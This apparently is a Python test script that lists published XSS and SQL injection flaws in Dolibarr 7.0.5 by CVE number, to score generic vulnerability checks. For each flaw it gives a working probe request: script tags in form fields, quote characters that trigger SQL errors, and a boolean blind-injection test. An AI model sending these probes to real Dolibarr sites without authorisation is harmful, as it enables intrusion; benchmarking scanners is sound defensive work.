#!/usr/bin/env python3
"""Dolibarr 7.0.5's published flaws, to score the generic checks on (see
../generic-checks/published.py)."""
import os
import re
import sys

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "generic-checks"))
import setup  # noqa: E402
from published import TAG, Flaw, main, quote  # noqa: E402

# A syntax error only: an unknown column is also what a name stripped of
# its quotes gives.
SQL_ERROR = "error in your SQL syntax"
COMPANY = {"action": "update", "socid": 2, "name": "Globex", "client": 1, "fournisseur": 0, "status": 1, "country_id": 1}
USER = {"action": "update", "id": 2, "lastname": "Alice", "login": "alice", "employee": 1, "admin": 0, "entity": 1}
PRODUCT = {"action": "update", "id": 2, "ref": "P-2", "label": "x", "statut": 1, "statut_buy": 1, "desiredstock": 5}


XSS = re.escape(TAG)


def company(s):
    form = s.get("/societe/card.php?socid=2&action=edit")[2]
    return {**COMPANY, "code_client": re.search(r'name="code_client"[^>]*value="([^"]*)"', form).group(1)}


def follows_condition(s, body):
    """The page shows no error, but its line only where the condition holds."""
    return "FA2612-0001" in body and "FA2612-0001" not in s.get("/accountancy/customer/card.php?id=" + quote("1 and 1=2"))[2]


# The flaw, its kind, page, parameter, and the request that proves it.
FLAWS = [
    Flaw("CVE-2018-19993", "xss", "/public/notice.php", "transphrase", lambda s: s.get("/public/notice.php?transphrase=" + quote(TAG)), XSS),
    Flaw("CVE-2020-14475", "xss", "/public/notice.php", "transkey", lambda s: s.get("/public/notice.php?transkey=" + quote(TAG)), XSS),
    Flaw("CVE-2018-19799", "xss", "/exports/export.php", "datatoexport",
     lambda s: s.get("/exports/export.php?step=2&datatoexport=" + quote(TAG)), XSS),
    Flaw("CVE-2019-19212", "xss", "/product/fournisseurs.php", "qty",
     lambda s: s.post("/product/fournisseurs.php?id=1&action=add_price", {"id": 1, "action": "add_price", "qty": '">' + TAG}), XSS),
    Flaw("CVE-2024-34051", "xss", "/compta/paiement/card.php", "facid",
     lambda s: s.get("/compta/paiement/card.php?id=1&action=valide&facid=" + quote(TAG)), XSS),
    Flaw("CVE-2020-9016", "xss", "/public/error-404.php", "Referer", lambda s: s.get("/public/error-404.php", {"Referer": TAG}), XSS),
    Flaw("CVE-2018-19995", "xss", "/user/card.php", "address", lambda s: s.post("/user/card.php?id=2", {**USER, "address": "a" + TAG}), XSS),
    Flaw("CVE-2018-19995", "xss", "/user/card.php", "town", lambda s: s.post("/user/card.php?id=2", {**USER, "town": "t" + TAG}), XSS),
    Flaw("CVE-2020-13828", "xss", "/product/card.php", "label", lambda s: s.post("/product/card.php", {**PRODUCT, "label": "w" + TAG}), XSS),
    Flaw("CVE-2020-13828", "xss", "/product/card.php", "customcode",
     lambda s: s.post("/product/card.php", {**PRODUCT, "customcode": "c" + TAG}), XSS),
    Flaw("CVE-2020-13828", "xss", "/societe/card.php", "name_alias",
     lambda s: s.post("/societe/card.php?socid=2", {**company(s), "name_alias": "a" + TAG}), XSS),
    Flaw("CVE-2020-13828", "xss", "/adherents/card.php", "societe",
     lambda s: s.post("/adherents/card.php", {"action": "add", "typeid": 1, "morphy": "phy", "lastname": "M", "societe": "s" + TAG}), XSS),
    Flaw("CVE-2022-22293", "xss", "/admin/limits.php", "MAIN_MAX_DECIMALS_TOT",
     lambda s: s.post("/admin/limits.php", {"action": "update", "MAIN_MAX_DECIMALS_UNIT": 5, "MAIN_MAX_DECIMALS_TOT": "2" + TAG,
                                            "MAIN_MAX_DECIMALS_SHOWN": 8}), XSS),
    Flaw("CVE-2019-25710", "sqli", "/admin/dict.php", "rowid", lambda s: s.get("/admin/dict.php?id=3&action=activate&rowid=9'"), SQL_ERROR),
    Flaw("CVE-2024-5314", "sqli", "/admin/dict.php", "sortfield", lambda s: s.get("/admin/dict.php?id=3&sortfield=zz'&sortorder=ASC"), SQL_ERROR),
    Flaw("CVE-2024-5314", "sqli", "/admin/dict.php", "sortorder", lambda s: s.get("/admin/dict.php?id=3&sortfield=code&sortorder=zz'"), SQL_ERROR),
    Flaw("CVE-2024-5315", "sqli", "/commande/list.php", "viewstatut", lambda s: s.get("/commande/list.php?viewstatut=1'"), SQL_ERROR),
    Flaw("CVE-2018-19998", "sqli", "/user/card.php", "employee", lambda s: s.post("/user/card.php?id=2", {**USER, "employee": "1'"}), SQL_ERROR),
    Flaw("CVE-2018-19994", "sqli", "/product/card.php", "desiredstock",
     lambda s: s.post("/product/card.php", {**PRODUCT, "action": "add", "type": 0, "ref": "P-9", "price": 1, "desiredstock": "5'"}), SQL_ERROR),
    Flaw("CVE-2021-36625", "sqli", "/societe/card.php", "country_id",
     lambda s: s.post("/societe/card.php?socid=2", {**company(s), "country_id": "1'"}), SQL_ERROR),
    Flaw("CVE-2026-33944", "sqli", "/societe/card.php", "lt1",
     lambda s: s.post("/societe/card.php?socid=2", {**company(s), "country_id": 4, "localtax1assuj_value": 1, "lt1": "1'"}), SQL_ERROR),
    Flaw("CVE-2020-14443", "sqli", "/accountancy/customer/card.php", "id",
     lambda s: s.get("/accountancy/customer/card.php?id=" + quote("1 and 1=1")), follows_condition),
]


def signed_in():
    s = setup.Session()
    if not s.login():
        sys.exit("couldn't sign in")
    return s


if __name__ == "__main__":
    main(FLAWS, signed_in)
